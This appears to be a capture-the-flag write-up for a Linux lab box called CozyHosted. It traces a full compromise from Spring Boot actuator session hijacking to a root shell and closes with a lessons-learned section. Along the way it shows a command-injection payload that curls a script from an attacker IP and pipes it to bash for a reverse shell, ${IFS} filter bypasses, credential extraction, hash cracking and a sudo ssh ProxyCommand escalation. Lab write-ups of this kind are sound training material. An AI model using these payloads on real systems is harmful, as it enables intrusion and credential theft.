# CozyHosted

> **OS:** Linux
> **Difficulty:** [unverified]
> **Status:** Rooted

## TL;DR

Spring Boot actuator → session hijack → `${IFS}`-bypassed command injection → JAR config DB creds → bcrypt crack → password reuse → `sudo ssh` ProxyCommand exploit → root.

## Foothold

### Initial access via actuator

- Discovered the Spring Boot endpoint `/actuator/sessions`.
- Extracted an active session token: `44FBAF8BC4DA12CB7D7EC3CEEBB36947` belonging to user `kanderson`.
- Hijacked the session to access authenticated areas of the application.

### Command injection → shell

- The `/executessh` endpoint was vulnerable to command injection.
- A whitespace filter blocked spaces — bypassed using `${IFS}`.

  ```
  ;curl${IFS}10.10.16.2:8000/shell.sh|bash;
  ```

- Got a reverse shell as the `app` user.

## Lateral Movement

### Database credentials from the JAR

```
unzip /app/cloudhosting-0.0.1.jar
# BOOT-INF/classes/application.properties
# postgres : Vg&nvzAQ7XxR
```

### Password cracking

- Dumped the user table from PostgreSQL.
- Cracked a bcrypt hash with John the Ripper: `admin:manchesterunited`.
- That password was reused for the system user `josh`.

## Privilege Escalation

```bash
sudo -l
# (root) /usr/bin/ssh *
```

Abused `sudo ssh`'s `ProxyCommand` option:

```bash
sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x
```

Root shell.

## Lessons learned

### Spring Boot

- Always check `/actuator/*` on Java web apps.
- `/actuator/sessions` is a session-token goldmine.
- Extract JAR files for embedded credentials: `unzip app.jar`, then look in `BOOT-INF/classes/application.properties`.

### Command-injection bypasses

- Whitespace blocked? Try `${IFS}`, `$IFS$9`, or `%09` (tab).
- Test simple payloads first (`;whoami;`) before crafting reverse shells.
- Error messages frequently leak execution results.

### Session hijacking

- Stolen session tokens = instant access; no password required.
- Browser DevTools → Application → Cookies → set the stolen value.
- Or with curl: `curl -H "Cookie: JSESSIONID=value"`.

### Password cracking

- bcrypt is slow — use a strong wordlist (rockyou.txt).
- `john --wordlist=rockyou.txt hashes.txt`.
- Always try recovered passwords on every SSH and system account.

### Privilege escalation

- **First check:** `sudo -l`.
- GTFOBins.github.io is the reference for sudo/SUID abuses.
- `sudo ssh` is an underrated path — `ProxyCommand` runs as root before authentication.

### Database enumeration

- Non-interactive PostgreSQL avoids pager issues over tunnels:

  ```bash
  PGPASSWORD='pass' psql -h localhost -U user -d db -c "query"
  ```

### General CTF wisdom

- Enumerate everything: `/robots.txt`, `/actuator`, `/.git`, `/admin`.
- Framework-specific paths beat generic wordlists.
- Password reuse is everywhere.
- Read error messages carefully — they leak info.
- Check sudo rights before hunting kernel exploits.
